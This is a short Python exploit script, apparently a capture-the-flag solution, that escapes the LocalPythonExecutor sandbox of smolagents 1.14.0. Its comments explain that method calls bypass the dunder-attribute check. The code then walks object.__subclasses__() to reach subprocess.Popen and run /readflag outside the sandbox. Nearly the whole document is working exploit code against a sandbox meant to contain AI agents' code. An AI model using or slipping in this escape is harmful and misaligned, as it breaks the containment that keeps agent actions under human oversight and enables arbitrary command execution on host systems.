# smolagents 1.14.0 LocalPythonExecutor escape
# 1.14.0 blocks dunder ATTRIBUTE READS (evaluate_attribute + nodunder_getattr) but the
# METHOD-CALL path in evaluate_call does a raw getattr(obj, attr) with no dunder check.
# type(1).mro()[-1] -> object; object.__subclasses__() reached as a call -> every loaded class.
# subprocess.Popen is already imported by smolagents; calling its constructor is not blocked
# (a class is not a module/dict/function), and the child inherits fd 1.
P = [k for k in type(1).mro()[-1].__subclasses__() if 'subprocess.Popen' in str(k)][0]
p = P(['/readflag'])
p.wait()
